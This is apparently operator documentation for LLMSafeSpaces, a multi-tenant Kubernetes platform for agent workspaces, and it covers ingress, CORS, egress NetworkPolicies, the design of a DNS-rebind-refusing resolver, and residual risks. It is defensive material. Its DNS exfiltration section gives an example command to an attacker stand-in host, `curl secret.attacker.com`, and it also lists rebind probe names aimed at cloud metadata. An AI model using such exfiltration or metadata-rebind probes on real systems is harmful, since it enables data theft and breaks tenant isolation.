# Networking

This page covers the network topology of an LLMSafeSpaces deployment: ingress patterns and TLS termination, the workspace NetworkPolicy (default-deny ingress, RFC1918/CGNAT/metadata-blocked egress), the per-workspace external-egress allowlist mechanism, IPv6 caveats, and DNS exfiltration considerations. Networking is where multi-tenant isolation is most visible to operators, so this page spends time on the threat-model assumptions behind each policy.

## On this page

- [Topology](#topology)
- [Ingress and TLS termination](#ingress-and-tls-termination)
- [The workspace NetworkPolicy](#the-workspace-networkpolicy)
- [Egress allowlisting](#egress-allowlisting)
- [Datastore NetworkPolicies](#datastore-networkpolicies)
- [API ingress restriction](#api-ingress-restriction)
- [IPv6 caveats](#ipv6-caveats)
- [DNS exfiltration](#dns-exfiltration)
- [CNI considerations](#cni-considerations)

---

## Topology

```mermaid
graph TB
    USER["Clients<br/>(browser / SDK / MCP)"] -->|HTTPS/JWT| INGRESS["Ingress controller<br/>(TLS termination)"]
    INGRESS -->|HTTP| API["LLMSafeSpaces API<br/>(Gin, :8080)"]
    API -->|pgx/TLS| PG["PostgreSQL"]
    API -->|go-redis/auth| REDIS["Redis / Valkey"]
    API -->|K8s API| K8S["kube-apiserver"]
    CTRL["Controller<br/>(controller-runtime)"] -->|K8s API| K8S
    CTRL -->|HTTP :4098| WSPOD["Workspace pods<br/>(agentd admin port)"]
    API -->|HTTP :4097<br/>(plain, pod IP)| WSPOD
    WSPOD -->|egress filtered| EXT["External internet<br/>(LLM APIs, package registries)"]
    PROM["Prometheus"] -->|HTTP :4098| WSPOD
```

Key properties:

- **Client → API** is HTTPS, terminated at the ingress. The API itself listens on plain HTTP.
- **API → workspace pod** is plain HTTP to the pod IP on the agentd user port (4097). This is accepted risk G4 (no mTLS); a service mesh can add it.
- **Controller → workspace pod** is plain HTTP on the agentd admin port (4098) for health polling and `/metrics`.
- **Workspace pod → external** is filtered by the workspace egress NetworkPolicy.

---

## Ingress and TLS termination

The API service does not terminate TLS. Terminate it at an ingress controller:

```yaml
frontend:
  enabled: true
  ingress:
    enabled: true
    host: app.example.com
    tls: true              # default since RT-6.14
    tlsSecret: ""          # provide a name or let cert-manager issue one
```

### Trusting forwarded headers

The API trusts the ingress to set `X-Forwarded-Proto` and `Host` correctly. For **per-org OIDC SSO**, the platform no longer derives the callback URL from these headers — `oidc.redirectBaseUrl` must be set explicitly (fail-loud hardening, see [OIDC SSO](oidc-sso.md#redirect-base-url)). The IdP's registered-redirect-URI check is the remaining defense-in-depth when the header path was used.

### Security headers

The frontend ingress ships default annotations for ingress-nginx that set CSP, X-Frame-Options, HSTS, X-Content-Type-Options, and Referrer-Policy:

```yaml
annotations:
  nginx.ingress.kubernetes.io/configuration-snippet: |
    more_set_headers "Content-Security-Policy: default-src 'self'; connect-src 'self' wss:; ...; frame-ancestors 'none'; base-uri 'self'; form-action 'self'";
    more_set_headers "X-Frame-Options: DENY";
    more_set_headers "Strict-Transport-Security: max-age=31536000; includeSubDomains";
```

If you use a different ingress (Traefik, HAProxy), override `annotations` with your controller's equivalent header-injection annotations. CSP `frame-ancestors 'none'` + `X-Frame-Options: DENY` together block clickjacking; HSTS prevents downgrade attacks.

### CORS at the edge

!!! warning "Ingress-controller CORS middleware overrides the app's CORS headers"
    The API process emits its own CORS response headers via `middleware.SecurityMiddleware` (`api/internal/middleware/security.go`). When a browser makes a cross-origin request (e.g. a separate `chat.example.com` frontend talking to `api.example.com`), **any ingress-controller middleware that sets an `Access-Control-*` response header will overwrite the app's value**, not merge with it. This is by design in Traefik's Headers middleware (`pkg/middlewares/headers/header.go:PostRequestModifyResponseHeaders` — unconditional `res.Header.Set()` for `Allow-Origin`, `Allow-Credentials`, and `Expose-Headers` on every actual response) and equivalent middlewares in other controllers.

    If your ingress CORS middleware lists fewer headers than the app emits, **the missing headers silently disappear from the browser's view** even though they remain physically present on the wire. The API has no way to detect or warn about this — it correctly emitted the headers, and the edge correctly overwrote them.

The app emits these CORS-exposed headers (pinned in `DefaultSecurityConfig().ExposedHeaders`, `security.go:64`):

| Header | Source | Used by frontend for |
|---|---|---|
| `X-Request-ID` | request middleware | Correlating client-side errors with server logs |
| `X-RateLimit-Limit` | rate-limit middleware | Showing the user their quota ceiling |
| `X-RateLimit-Remaining` | rate-limit middleware | Showing the user their remaining quota |
| `X-RateLimit-Reset` | rate-limit middleware | Showing the user when their quota resets |
| `X-Next-Cursor` | message-history pagination (`GetHistory`) | Driving `useInfiniteQuery.hasNextPage` — the "Load earlier messages" button |

If **any** of these are missing from the browser's view, the corresponding frontend feature silently breaks. The most user-visible: a missing `X-Next-Cursor` causes the "Load earlier messages" button to never render (the cursor is on the wire but invisible to JS, so `hasNextPage` stays `false`).

#### Traefik

Traefik's Headers middleware activates its CORS code path when **any** `accessControl*` field is set on the Middleware CR. Once activated, `PostRequestModifyResponseHeaders` unconditionally overwrites `Access-Control-Expose-Headers` on every actual response with the middleware's list — the app's value is discarded. Traefik does NOT overwrite `Allow-Headers`, `Allow-Methods`, or `Max-Age` on actual responses (those are only set on preflight `OPTIONS` responses inside `processCorsHeaders`), so a misconfigured Traefik middleware produces a confusing wire response where some CORS headers match the app and only `Expose-Headers` matches Traefik.

To deploy LLMSafeSpaces behind Traefik with a cross-origin frontend, your API ingress needs a Middleware that mirrors the app's CORS config in full:

```yaml
apiVersion: traefik.io/v1alpha1
kind: Middleware
metadata:
  name: llmsafespaces-api-cors
  namespace: llmsafespaces
spec:
  headers:
    accessControlAllowOriginList:
      - https://chat.example.com    # your frontend origin
    accessControlAllowMethods:
      - GET
      - POST
      - PUT
      - PATCH
      - DELETE
      - OPTIONS
    accessControlAllowHeaders:
      - Accept
      - Authorization
      - Content-Type
      - X-Requested-With
      - X-Request-Id
    accessControlAllowCredentials: true   # required — frontend uses cookie auth
    accessControlExposeHeaders:
      - X-Request-Id                     # ↑↑↑ must mirror the app's full list
      - X-RateLimit-Limit                # omitting any of these silently
      - X-RateLimit-Remaining            # breaks the corresponding frontend
      - X-RateLimit-Reset                # feature — see the table above
      - X-Next-Cursor
    # Preflight (OPTIONS) cache duration. Traefik intercepts OPTIONS preflight
    # (the app never sees it), so this value becomes the *effective* preflight
    # cache duration for the browser. The app's own MaxAge is 86400 (security.go);
    # pick whichever value matches your operator posture — operators who copy
    # this example verbatim get 600s (10 min), which is conservative but safe.
    accessControlMaxAge: 600
    addVaryHeader: true
```

Bind it to the API ingress via annotation (CORS middleware MUST run before any shared security-headers chain so its `Allow-Origin`/`Allow-Methods` are what Traefik returns on short-circuited preflight):

```yaml
apiVersion: networking.k8s.io/v1
kind: Ingress
metadata:
  name: llmsafespaces-api
  annotations:
    traefik.ingress.kubernetes.io/router.middlewares: llmsafespaces-llmsafespaces-api-cors@kubernetescrd
```

!!! tip "Verifying on the wire"
    After deploying, verify the live response exposes all 5 headers. **The expose-list check is unauthenticated** (set by `SecurityMiddleware` pre-routing, visible on any response); **the cursor check requires authentication** (`X-Next-Cursor` is set by `GetHistory` post-auth, only on paginated message responses):

    ```bash
    # Expose-list check (no auth needed — any response shows it):
    curl -sI -H "Origin: https://chat.example.com" \
      "https://api.example.com/api/v1/auth/config" \
      | grep -i 'access-control-expose'
    # Expect: access-control-expose-headers: X-Request-Id, X-RateLimit-Limit,
    #         X-RateLimit-Remaining, X-RateLimit-Reset, X-Next-Cursor

    # Cursor visibility check (auth required — use a real session token):
    curl -sI -H "Origin: https://chat.example.com" \
         -H "Authorization: Bearer $TOKEN" \
         -H "Cookie: lsp_session=$TOKEN" \
      "https://api.example.com/api/v1/workspaces/<ws>/sessions/<ses>/message?limit=1" \
      | grep -iE 'access-control-expose|x-next-cursor'
    # Expect: x-next-cursor: msg_...  (visible to JS only if expose-list includes it)
    ```

    If only `X-Request-Id` shows up in the expose-list, the middleware's expose-list has bit-rotted against the app.

!!! warning "Drift hazard"
    The expose-list above is pinned to the app's `DefaultSecurityConfig().ExposedHeaders`. If the app adds a new CORS-exposed header in a future release (e.g. for a new pagination or quota feature), the Traefik middleware will silently strip it until this list is updated. There is no automated check — the regression test in `api/internal/middleware/security_exposed_headers_test.go` covers the app only, not the edge. When upgrading LLMSafeSpaces, diff `security.go:ExposedHeaders` against your middleware's `accessControlExposeHeaders` and reconcile.

#### Other ingress controllers

The same override semantics apply to any middleware that injects CORS response headers — HAProxy's `http-response set-header`, nginx-ingress's `more_set_headers`, Envoy Gateway's CORS filter, etc. The general principle: **either let the app own CORS entirely (set no `Access-Control-*` headers at the edge), or mirror the app's full CORS config at the edge**. Don't do half-and-half.

---

## The workspace NetworkPolicy

When `networkPolicy.enabled=true` (the default), the chart ships two workspace policies:

### 1. Default-deny ingress (`workspace-default-deny-ingress`)

Without this, any pod in the cluster — including other tenants' workspaces — can reach a workspace pod. The policy denies all ingress by default, then explicitly allows:

- The **API** (so the proxy can reach the agentd user port 4097).
- The **controller** (so health polling on admin port 4098 doesn't time out — without this, the 3-strike threshold trips, the controller kills and recreates the pod, and the cycle repeats).
- **Prometheus** (when the agentd PodMonitor is enabled, so `/metrics` on 4098 is scrapable).

The pod selectors are configurable:

```yaml
networkPolicy:
  apiPodLabelSelector:
    app.kubernetes.io/name: llmsafespaces
    app.kubernetes.io/component: api
  controllerPodLabelSelector:
    app.kubernetes.io/name: llmsafespaces
    app.kubernetes.io/component: controller
  prometheusPodLabelSelector:
    app.kubernetes.io/name: prometheus
  prometheusNamespace: ""   # defaults to release ns; set to e.g. "monitoring"
```

### 2. Default-deny egress (`workspace-egress`)

When `networkPolicy.workspaceEgress=true` (the default), egress is denied by default with explicit allowances for DNS plus operator-specified CIDRs.

**Allowed egress:**

```yaml
networkPolicy:
  allowedEgressCIDRs:
    - 0.0.0.0/0   # default: all public internet
```

**Blocked egress** (the threat-model A2 baseline — sandbox pods should never reach in-cluster services or cloud metadata):

```yaml
networkPolicy:
  blockedEgressCIDRs:
    - 10.0.0.0/8        # RFC1918 — in-cluster service ranges, internal admin endpoints
    - 172.16.0.0/12     # RFC1918
    - 192.168.0.0/16    # RFC1918
    - 169.254.0.0/16    # link-local + cloud metadata (169.254.169.254)
    - 100.64.0.0/10     # CGNAT — managed K8s pod CIDRs (AKS, some EKS, k3s default)
    - 127.0.0.0/8       # loopback
    - 224.0.0.0/4       # multicast
```

This list mirrors `privateOrInternalCIDRs` in [`controller/internal/workspace/network_policy.go`](https://github.com/lenaxia/LLMSafeSpaces/blob/main/controller/internal/workspace/network_policy.go). Keep both in sync; the chart test `TestG16_DefaultRender_BlockedEgressIncludesAllControllerSideCIDRs` pins parity.

**DNS** is allowed only to the workspace DNS resolver (see [Workspace network sandbox](#workspace-network-sandbox)); the internet rule covers every port except 53 and 853, so a workspace cannot query kube-dns or a public resolver directly. With `workspaceDNS.enabled=false` the DNS rule targets kube-dns instead:

```yaml
networkPolicy:
  dnsNamespace: kube-system
  dnsPodLabelSelector:
    k8s-app: kube-dns
```

!!! danger "Disabling the workspace egress NetworkPolicy"
    Kubernetes NetworkPolicy **unions** allow rules across all policies attached to a pod, so this NP (internet minus internal ranges) widens a stricter CNP allowlist. Setting `networkPolicy.workspaceEgress.enabled=false` is still supported, but **the render fails** unless a replacement is in place: either `networkPolicy.cilium.enabled=true` (the chart then always renders the non-widening internal deny) or the replacement is declared in `networkPolicy.workspaceEgress.externalPolicies`. The controller refuses to create workspace pods while any declared policy is missing. This closes the 2026-12 incident class: prod disabled this NP in favor of a CNP that had since been deleted, and workspaces ran with no egress policy.

---

## Workspace network sandbox

Added after the 2026-12 GuardDuty findings (workspace pods looked up `169.254.169.254.nip.io`, an IMDS DNS-rebind probe). **Workspace internet egress stays unfiltered by design**; the sandbox closes internal ranges only.

| Layer | Where | What it does |
|---|---|---|
| Egress NetworkPolicy | `workspace-network-policy.yaml` | Allow-list: DNS to the workspace resolver; the platform endpoints below; `0.0.0.0/0` and `::/0` minus every internal range, on every port except 53/853. |
| Cilium internal deny | `workspace-sandbox-cilium.yaml` (`networkPolicy.cilium.enabled`) | `egressDeny` rules, which win over **every** allow from any policy: `host`, `remote-node`, `kube-apiserver`, `health` and `unmanaged` entities; the internal CIDRs; every pod outside the platform endpoints; DNS to the world. `enableDefaultDeny` is off, so on its own it never blocks the internet. Rendered even with the NP disabled. |
| Workspace DNS resolver | `workspace-dns.yaml` (`workspaceDNS.enabled`, default on) | A dedicated CoreDNS only workspace pods use (the controller sets `dnsPolicy: None` with its ClusterIP). It answers REFUSED for DNS-rebind names before they leave the cluster. |
| Controller gate | `--required-sandbox-policies` | No workspace pod is created until every sandbox policy and the resolver Service exist in the workspace namespace. A missing one holds the workspace in Creating with a `PodBuildFailed` condition naming it, re-checked every 30 s. |

**Denied ranges**: `169.254.0.0/16` (IMDS and link-local), `fc00::/7` (includes the IPv6 IMDS `fd00:ec2::254`), `fe80::/10`, RFC1918, CGNAT `100.64.0.0/10`, loopback, multicast, `0.0.0.0/8`, and `networkPolicy.clusterCIDRs` (`vpc`, `node`, `pod`, `service`, `kubeAPIServer`). With `networkPolicy.profile: production` the render fails if any of `vpc`, `node`, `pod` or `service` is empty.

**Required platform endpoints** (the only in-cluster destinations a workspace reaches):

| Endpoint | Selector, port | Used for |
|---|---|---|
| Workspace DNS resolver | release ns, `app.kubernetes.io/component=workspace-dns`, UDP/TCP 53 | all name resolution |
| Platform API (`<release>-api`) | release ns, `networkPolicy.apiPodLabelSelector`, TCP `api.service.port` (8080) | pod bootstrap and resync-secrets, the agentd relay WebSocket, board/MCP tools |
| Inference relay router | release ns, `app.kubernetes.io/component=relay-router`, TCP 8080 | only with `controller.inferenceRelay.enabled` or `allowRelayRouterEgress` |
| llm-relay router | `relayOnlyKeyDelivery.namespace`, `app.kubernetes.io/name=llm-relay-router`, TCP 8090 | only with `relayOnlyKeyDelivery.enabled` |
| Operator grants (e.g. kubernetes-mcp) | a separate NetworkPolicy, plus the namespace in `networkPolicy.cilium.internalDeny.allowedNamespaces` | per-user grants |

Everything public (LLM providers, registries, git hosts, the public API origin `api.<domain>`) goes over the internet rule. The workspace event bus (`controller.workspaceEventbusAddr`) has no workspace egress rule today; it is not used in production.

**DNS-rebind refusal.** The resolver refuses, with REFUSED:

- in every zone, names with a private, link-local or CGNAT IPv4 address written in them, dotted or dashed (`169.254.169.254.nip.io`, `x-10-0-0-1.example.com`);
- inside the wildcard-IP zones (`workspaceDNS.rebindZones`: nip.io, sslip.io, xip.io, traefik.me, local.gd, 1u.ms, rbndr.us, rebind.it, rebind.network), also the hex (`a9fea9fe.nip.io`) and IPv6 (`fd00-ec2--254.sslip.io`) spellings;
- every name in `workspaceDNS.extraBlockedZones`.

Loopback spellings (`127.0.0.1.nip.io`) still resolve: they reach only the pod itself. Public addresses via nip.io (`203-0-113-5.nip.io`) keep working.

*Why a dedicated CoreDNS and not a Cilium DNS rule*: Cilium L7 DNS rules only allow-list names (no deny patterns), an L4 allow on port 53 from any other policy switches the L7 rule off, and `toFQDNs` is not supported in deny rules. The cluster CoreDNS is not chart-owned and cannot tell workspace pods from other pods (with ENI IPAM they share subnets). A resolver that only workspace pods use is scoped by construction.

**Residual risk**

- A name with no address in it whose record points at an internal address (attacker-controlled `rebind.attacker.com A 169.254.169.254`) still resolves: CoreDNS cannot filter answers. The connection is then dropped by the egress deny, which is the primary control. The lookup may still reach the VPC resolver and show up in GuardDuty.
- DNS over HTTPS on 443 bypasses the resolver (it is internet traffic); the answers are still subject to the egress deny.
- The EKS **public** API endpoint is an internet address and stays reachable. Workspace pods carry no Kubernetes API credential (no service-account token automount). Restrict it with the cluster's `publicAccessCidrs`.
- ICMP to the internet is not allowed by the NetworkPolicy (its internet rule lists TCP/UDP port ranges so it can skip 53/853).
- `legacyClusterDNSEgress: true` (the rollout lever for pods created before the resolver) lets a workspace query kube-dns directly and skip the rebind refusal. Turn it off once the workspaces have been recycled.
- Without Cilium, the NetworkPolicy alone is the control: a widening allow policy from elsewhere is unioned with it.

### Example (EKS + Cilium ENI mode)

```yaml
networkPolicy:
  profile: production
  clusterCIDRs:
    vpc: ["10.42.0.0/16"]
    node: ["10.42.0.0/16"]
    pod: ["10.42.0.0/16"]      # ENI IPAM: pod IPs are VPC IPs
    service: ["172.20.0.0/16"]
  cilium:
    enabled: true
    internalDeny:
      allowedNamespaces: [kubernetes-mcp]
workspaceDNS:
  legacyClusterDNSEgress: true   # first release only, then remove
```

The e2e `scripts/workspace-egress-sandbox-e2e.sh` (workflow `workspace-egress-sandbox-e2e.yml`) runs this on kind with Cilium and fails if a workspace pod reaches any internal target.

---

## Egress allowlisting

The default `allowedEgressCIDRs: ["0.0.0.0/0"]` with RFC1918/CGNAT/metadata blocking is the "allow public internet, block internal" baseline (the `public` posture). For tighter deployments, switch to the destination-allowlist posture (**#821**) instead of narrowing `allowedEgressCIDRs`:

### Destination allowlist mode (#821)

```yaml
networkPolicy:
  workspaceEgress:
    mode: allowlist          # public (default) | allowlist
    allowlist:
      # Data-plane: LLM inference endpoints (direct-to-Zen, provider APIs)
      llmCIDRs:
        - 203.0.113.0/24     # example — resolve your real endpoints
      # Tooling: package registries + git hosts (the #821 data-plane/tooling
      # split; enabled=false yields an LLM/relay-only posture)
      tooling:
        enabled: true
        cidrs:
          - 198.51.100.0/24  # example
```

In `allowlist` mode the general public-internet rule is **not rendered**. Egress is limited to:

| Path | Mechanism | Ports |
|---|---|---|
| DNS | pod selector (`dnsNamespace` / `dnsPodLabelSelector`) | UDP+TCP 53 |
| API relay WebSocket | in-namespace API pod selector | TCP `.Values.api.service.port` (8080 by default) |
| Relay-router (fleet-enabled clusters) | pod selector | TCP 8080 |
| `allowlist.llmCIDRs` | ipBlock (data-plane group) | TCP 443/80 |
| `allowlist.tooling.cidrs` | ipBlock (tooling group) | TCP 443/80 |
| `networkPolicy.extraEgressCIDRs` | plain ipBlock — all-ports escape hatch for operator-accepted **internal** destinations | all |

With every group empty, `allowlist` mode is the strictest posture: DNS plus the in-cluster platform paths only. That posture is forward-compatible with the relay-only data-plane planned in #820 — an `llm-relay` namespace/router slots in as another selector rule without redesign.

**Why the mode default stays `public` (staged rollout):** the default product surface — direct-to-Zen inference plus agents installing arbitrary packages — is served from CDN-fronted endpoints (opencode.ai resolves into Cloudflare space; pypi.org into Fastly; registry.npmjs.org into Cloudflare; verified 2026-09). Chart-shipped CIDR defaults would either rot as CDNs rebalance, or — if whole CDN ranges are shipped — re-admit the exfiltration channel via free attacker-usable hosting on those CDNs (GitHub Pages/gists, Cloudflare-proxied sites). Resolve your destinations at deploy time (`dig +short pypi.org registry.npmjs.org opencode.ai`) and pin them in the groups.

**Group entries must be public CIDRs — guarded at render time for well-formed input (IPv4 and IPv6).** The groups render as plain `ipBlock` rules: Kubernetes rejects `except:` entries that are not subnets of the `cidr`, so the shared `blockedEgressCIDRs` subtraction cannot be attached to narrow CIDRs (it is attached only to the `0.0.0.0/0` catch-all in `public` mode). A well-formed private/internal entry in a group (or a narrow private `allowedEgressCIDRs` entry) **fails the render** with an error naming the entry — covering the IPv4 private ranges (RFC1918, CGNAT, link-local/metadata, loopback, multicast) **and** the IPv6 internal ranges (ULA `fc00::/7`, link-local `fe80::/10`, multicast `ff00::/8`, loopback `::1`) — the latter matter because well-formed IPv6-internal CIDRs are API-valid, so no apply-time backstop exists for them. Scope of the guard, honestly: malformed spellings and hostnames pass the render but yield API-invalid ipBlocks that are rejected **loudly at apply time**; an aggregate CIDR spanning private space (e.g. `0.0.0.0/1`, `::/0`) is a residual silent case — contrived, not a plausible footgun; `extraEgressCIDRs` is unguarded by design (it exists to admit internal destinations). For in-cluster destinations, use `extraEgressCIDRs`.

### FQDN-based egress

Kubernetes `NetworkPolicy` does not support FQDN natively. To restrict egress by domain name, use a CNI that supports it:

- **Cilium** — `CiliumNetworkPolicy` with `toFQDNs` and a DNS proxy.
- **Calico** — `GlobalNetworkPolicy` with domain rules (FQDN-to-IP via DNS).

When you do this, **disable the chart's workspaceEgress NP** (see the danger callout above) so the union doesn't defeat your FQDN policy.

### Per-workspace egress

The platform supports per-workspace egress widening via the `spec.networkAccess.egress` field on the Workspace CRD: each declared domain is resolved to /32 ipBlocks by the controller at reconcile time (private/internal results are filtered) and emitted as a per-workspace NetworkPolicy. Because Kubernetes NetworkPolicy unions allow rules across all policies selecting a pod, these per-workspace destinations are added **on top of** whatever the chart-level posture permits — including `allowlist` mode, where workspaces can declare the registry/host set they need beyond the operator-pinned groups.

---

## Datastore NetworkPolicies

The chart ships NetworkPolicies blocking ingress to Postgres and Valkey except from the API deployment and the migration Job. Workspace pods (selectable by `component=workspace`) **cannot** reach the datastores directly. This is gated by `networkPolicy.enabled` and `datastore.networkPolicy.enabled`.

```yaml
datastore:
  networkPolicy:
    enabled: true
    postgresPodSelectorLabels:
      app: postgres       # match your Postgres pods
    valkeyPodSelectorLabels:
      app: valkey         # match your Valkey/Redis pods
```

The defaults match `local/postgres-redis.yaml`. If you deploy Postgres via the Bitnami chart, override with `{ app.kubernetes.io/name: postgresql }`.

---

## API ingress restriction

By default the API pod admits traffic from any source (the ingress controller + any in-cluster pod). There is an opt-in default-deny ingress policy for the API itself:

```yaml
networkPolicy:
  apiIngressRestricted: false   # opt-in
  apiIngressSourcePodSelector:  # allowed user-traffic source
    app.kubernetes.io/name: llmsafespaces
    app.kubernetes.io/component: frontend
```

When `true`, the policy admits only:

- The **controller** (internal org-status polls — already authenticated by the mandatory `LLMSAFESPACES_INTERNAL_TOKEN`, fail-closed).
- **kube-system** (kubelet probes).
- The pod selector above (typically your ingress controller / frontend).

The default is `false` because the user-traffic source is deployment-specific (ingress controller labels vary) and a wrong allowlist would lock users out. This policy is defense-in-depth, not the primary control. Enable it after confirming the ingress source selector matches your environment.

---

## IPv6 caveats

!!! info "IPv6 egress"
    The `public` posture renders `::/0` next to `0.0.0.0/0`, minus `networkPolicy.blockedEgressCIDRsV6` (ULA `fc00::/7` — which includes the IPv6 IMDS `fd00:ec2::254` — link-local, loopback, multicast) and the IPv6 entries of `networkPolicy.clusterCIDRs`. On IPv4-only clusters this has no effect.

---

## DNS exfiltration

DNS is allowed to the workspace DNS resolver on port 53 (UDP/TCP). This is required for the workspace to resolve any external host on boot. The threat: an agent can encode exfiltrated data in DNS query names (e.g. `curl secret.attacker.com` or a DNS-tunneling client).

### Current state

- DNS goes only to the workspace resolver: the internet rule skips ports 53 and 853, and with Cilium the internal deny also denies DNS to the world (G30 closed for plain DNS; DNS over HTTPS on 443 remains possible).
- There is no DNS query body inspection. This is accepted residual risk (G14): no code path inspects outbound HTTP request bodies either.

### Operator mitigations

| Mitigation | Effectiveness | Cost |
|---|---|---|
| Restrict DNS to kube-dns only (remove the `0.0.0.0/0` port-53 allowance via a stricter NP) | Blocks external resolvers; kube-dns still resolves everything | Low — but the union-with-`0.0.0.0/0` rule undermines this unless you tighten `allowedEgressCIDRs` |
| CoreDNS rate limiting + query logging | Detects high-volume exfil; doesn't prevent low-and-slow | Medium — CoreDNS plugin config |
| Cilium FQDN policy with DNS proxy | Inspects and allowlists DNS queries by name | High — requires Cilium and disabling the chart NP |
| Workspace DNS audit (`networkPolicy.dnsAudit`, Cilium) | Logs every workspace query with the workspace id, 30 days, admin-only; traces findings to a workspace/session. Detects, doesn't block | Low on Cilium — see [Workspace DNS audit log](dns-audit.md) |
| Egress proxy with body inspection (out of scope) | Would catch HTTP exfil too | High — not provided by the platform |

The platform's audit logging records DNS-related events at verbose level for forensic analysis, but does not block DNS-based exfiltration by default.

---

## CNI considerations

The chart's NetworkPolicies require a CNI that enforces `NetworkPolicy` resources. Validated options:

| CNI | NetworkPolicy enforcement | FQDN egress | Notes |
|---|---|---|---|
| **Calico** | Yes | Via `GlobalNetworkPolicy` | Most common choice; works out of the box. |
| **Cilium** | Yes | Via `CiliumNetworkPolicy` | Disable chart's `workspaceEgress` NP if using Cilium FQDN rules (union gotcha). |
| **Cloud CNIs** (VPC CNI, Azure CNI, GKE PD-VPC) | Varies | No | Verify your CNI enforces `NetworkPolicy`. Some require a policy controller add-on. |
| **Flannel** | **No** (without a plugin) | No | Not suitable for multi-tenant deployments without Calico policy layer. |

!!! fail "No NetworkPolicy controller = no isolation"
    If your CNI does not enforce `NetworkPolicy`, the chart's policies are inert. Workspace pods will have unrestricted ingress and egress. This breaks the threat-model A2 assumption. Do not run multi-tenant deployments on a CNI without policy enforcement.

### The Cilium migration gotcha

When migrating to Cilium with FQDN-based egress, you **must** disable the chart's `workspaceEgress` NP:

```yaml
networkPolicy:
  workspaceEgress: false   # let Cilium CNP own egress
```

Kubernetes NetworkPolicy unions allow rules across ALL policies attached to a pod. The chart's NP allows `0.0.0.0/0` (minus RFC1918), which would union with your Cilium FQDN allowlist to produce "allow everything public" — defeating the FQDN policy. This was discovered during the 2026-07-02 Cilium migration (documented in `ops-prod/docs/runbooks/cilium-migration.md` gotcha #10).

---

## The plain-HTTP pod network (gap G4)

The API↔workspace path (`http://<pod-ip>:4097`) and the controller↔workspace path (`http://<pod-ip>:4098`) are **plain HTTP**. This is accepted risk G4: a MITM on the pod network could intercept traffic, including the workspace basic-auth password the proxy injects.

### Mitigations

| Mitigation | Effectiveness | Cost |
|---|---|---|
| Service mesh mTLS (Linkerd, Istio) | High — encrypts all pod-to-pod traffic transparently | Medium — deploy + tune the mesh |
| NetworkPolicy restricting who can reach workspace pods | Medium — limits the attacker set to the API/controller pods | Low (shipped by default) |
| WireGuard / encrypted CNI (Cilium with WireGuard encryption) | High — encrypts node-to-node traffic | Low if already using Cilium |

The default-deny ingress NetworkPolicy is the primary mitigation shipped by the chart — only the API and controller can reach workspace pods. For higher assurance, add a service mesh.

---

## Service mesh guidance

If you deploy a service mesh for mTLS:

- **Linkerd** — automatic mTLS via sidecar injection. Annotate the workspace namespace for injection. The mesh encrypts API↔workspace traffic without app changes.
- **Istio** — mTLS via PeerAuthentication. More feature-rich but heavier. Ensure the workspace pods get the sidecar (may conflict with gVisor — test).
- **Cilium** (no sidecar) — transparent mTLS via the Cilium identity layer. Lightest option if already on Cilium.

!!! note "gVisor + service mesh compatibility"
    gVisor intercepts syscalls; service-mesh sidecars run as additional containers. Test that your mesh's sidecar works under `runsc`. Linkerd's `linkerd2-proxy` is generally compatible; Istio's `envoy` may need configuration.

---

## Related

- [Security Hardening](security.md) — the threat model these policies implement.
- [Multi-tenant Isolation](multi-tenant.md) — tenant identity and quotas.
- [Monitoring](monitoring.md) — Prometheus needs ingress to the agentd admin port.
- [Helm Values Reference](../reference/helm-values.md) — `networkPolicy.*`, `datastore.*`.
